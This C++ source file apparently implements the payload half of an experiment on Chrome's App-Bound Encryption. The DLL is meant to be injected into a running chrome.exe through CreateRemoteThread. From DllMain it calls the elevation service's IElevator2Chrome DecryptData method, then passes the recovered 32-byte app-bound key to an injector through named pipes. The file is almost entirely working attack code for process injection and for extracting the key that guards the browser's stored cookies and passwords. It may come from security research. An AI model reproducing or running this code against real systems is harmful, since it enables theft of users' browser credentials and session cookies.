// =====================================================================
// abe_a2_payload.dll
//
// Injected into a running chrome.exe via CreateRemoteThread + LoadLibraryW.
// Runs in DllMain(DLL_PROCESS_ATTACH), reads the APPB-stripped blob from
// a named pipe, calls IElevator2Chrome::DecryptData, and writes the
// 32-byte app_bound_key back through a second named pipe.
//
// This is the A2 payload. The COM call sequence is a direct port of
// AbeA1DirectDecryptExperiment.CallDecryptData from the A1 experiment.
//
// Interface layout (Chrome 152+, per DeepWiki / xaitax v0.18.1):
//   IUnknown             slots 0-2
//   RunRecoveryCRXElevated slot 3 (offset 24)
//   EncryptData            slot 4 (offset 32)
//   DecryptData            slot 5 (offset 40)  ← the boundary test
//   RunIsolatedChrome      slot 6 (offset 48)
//   AcceptInvitation       slot 7 (offset 56)
//
// Build (x64): cl.exe /LD /EHsc /O2 abe_a2_payload.cpp ole32.lib oleaut32.lib
// =====================================================================

#include <windows.h>
#include <objbase.h>
#include <oleauto.h>

// ---- Interface declaration (mirror of IElevatorChrome.cs) ----
// IUnknown is implicit; do not declare it. The MIDL_INTERFACE
// macro generates the IID reference for __uuidof.

MIDL_INTERFACE("1BF5208B-295F-4992-B5F4-3A9BB6494838")
IElevator2Chrome : public IUnknown
{
public:
    virtual HRESULT STDMETHODCALLTYPE RunRecoveryCRXElevated(
        LPCWSTR crx_path, LPCWSTR browser_app_id, LPCWSTR browser_version,
        LPCWSTR session_id, DWORD caller_proc_id, UINT_PTR * proc_handle) = 0;

    virtual HRESULT STDMETHODCALLTYPE EncryptData(
        DWORD protection_level, BSTR plaintext,
        BSTR * ciphertext, DWORD * last_error) = 0;

    virtual HRESULT STDMETHODCALLTYPE DecryptData(
        BSTR ciphertext, BSTR * plaintext, DWORD * last_error) = 0;

    virtual HRESULT STDMETHODCALLTYPE RunIsolatedChrome() = 0;
    virtual HRESULT STDMETHODCALLTYPE AcceptInvitation() = 0;
};

static const CLSID CLSID_Elevator =
    {0x708860E0, 0xF641, 0x4611, {0x88, 0x95, 0x7D, 0x86, 0x7D, 0xD3, 0x67, 0x5B}};

// ---- COM constants (mirror of ComInterop in A1) ----
static const DWORD RPC_C_AUTHN_DEFAULT_ = 0xFFFFFFFF;
static const DWORD RPC_C_AUTHZ_DEFAULT_ = 0xFFFFFFFF;
static const DWORD RPC_C_AUTHN_LEVEL_PKT_PRIVACY_ = 6;
static const DWORD RPC_C_IMP_LEVEL_IMPERSONATE_ = 3;
static const DWORD EOAC_DYNAMIC_CLOAKING_ = 0x40;

// ---- Named pipes. Must match the injector. ----
static const wchar_t *PIPE_BLOB = L"\\\\.\\pipe\\abe_a2_blob";
static const wchar_t *PIPE_KEY = L"\\\\.\\pipe\\abe_a2_key";

// ---- Read the blob from the injector ----
static bool ReadBlobFromPipe(unsigned char **out_bytes, DWORD *out_len)
{
    HANDLE h = CreateFileW(PIPE_BLOB, GENERIC_READ,
                           FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr);
    if (h == INVALID_HANDLE_VALUE)
        return false;

    DWORD len = 0, read = 0;
    if (!ReadFile(h, &len, sizeof(len), &read, nullptr) ||
        read != sizeof(len) || len == 0 || len > 8192)
    {
        CloseHandle(h);
        return false;
    }

    unsigned char *buf = (unsigned char *)HeapAlloc(GetProcessHeap(), 0, len);
    if (!buf)
    {
        CloseHandle(h);
        return false;
    }

    if (!ReadFile(h, buf, len, &read, nullptr) || read != len)
    {
        HeapFree(GetProcessHeap(), 0, buf);
        CloseHandle(h);
        return false;
    }

    CloseHandle(h);
    *out_bytes = buf;
    *out_len = len;
    return true;
}

// ---- Send the key back to the injector ----
static void SendKeyToPipe(const unsigned char *key, DWORD key_len)
{
    HANDLE h = CreateFileW(PIPE_KEY, GENERIC_WRITE,
                           FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
    if (h == INVALID_HANDLE_VALUE)
        return;

    DWORD written = 0;
    WriteFile(h, &key_len, sizeof(key_len), &written, nullptr);
    if (key_len > 0)
        WriteFile(h, key, key_len, &written, nullptr);

    CloseHandle(h);
}

// ---- The A2 boundary test. Same sequence as A1's CallDecryptData. ----
static HRESULT CallDecryptDataInProcess(
    const unsigned char *blob, DWORD blob_len,
    unsigned char **out_key, DWORD *out_key_len, DWORD *out_last_error)
{
    *out_key = nullptr;
    *out_key_len = 0;
    *out_last_error = 0;

    HRESULT hr = CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
    if (FAILED(hr) && hr != RPC_E_CHANGED_MODE)
        return hr;

    IElevator2Chrome *elevator = nullptr;
    hr = CoCreateInstance(CLSID_Elevator, nullptr, CLSCTX_LOCAL_SERVER,
                          __uuidof(IElevator2Chrome), (void **)&elevator);
    if (FAILED(hr))
        return hr;

    hr = CoSetProxyBlanket(elevator,
                           RPC_C_AUTHN_DEFAULT_,
                           RPC_C_AUTHZ_DEFAULT_,
                           (OLECHAR *)-1, // COLE_DEFAULT_PRINCIPAL
                           RPC_C_AUTHN_LEVEL_PKT_PRIVACY_,
                           RPC_C_IMP_LEVEL_IMPERSONATE_,
                           nullptr,
                           EOAC_DYNAMIC_CLOAKING_);

    if (FAILED(hr))
    {
        elevator->Release();
        return hr;
    }

    // Byte-length BSTR from the raw blob (same as SysAllocStringByteLen in A1).
    BSTR bstr_in = SysAllocStringByteLen((const char *)blob, blob_len);
    if (!bstr_in)
    {
        elevator->Release();
        return E_OUTOFMEMORY;
    }

    BSTR bstr_out = nullptr;
    DWORD last_error = 0;

    hr = elevator->DecryptData(bstr_in, &bstr_out, &last_error);
    *out_last_error = last_error;

    if (SUCCEEDED(hr) && bstr_out != nullptr)
    {
        UINT len = SysStringByteLen(bstr_out);
        unsigned char *key = (unsigned char *)HeapAlloc(GetProcessHeap(), 0, len);
        if (key)
        {
            memcpy(key, bstr_out, len);
            *out_key = key;
            *out_key_len = len;
        }
        SysFreeString(bstr_out);
    }

    SysFreeString(bstr_in);
    elevator->Release();
    return hr;
}

// ---- DllMain: run the boundary test on process attach ----
BOOL APIENTRY DllMain(HMODULE, DWORD reason, LPVOID)
{
    if (reason != DLL_PROCESS_ATTACH)
        return TRUE;

    unsigned char *blob = nullptr;
    DWORD blob_len = 0;

    if (!ReadBlobFromPipe(&blob, &blob_len))
        return TRUE;

    unsigned char *key = nullptr;
    DWORD key_len = 0;
    DWORD last_error = 0;

    CallDecryptDataInProcess(blob, blob_len, &key, &key_len, &last_error);
    SendKeyToPipe(key, key_len);

    if (key)
        HeapFree(GetProcessHeap(), 0, key);
    HeapFree(GetProcessHeap(), 0, blob);
    return TRUE;
}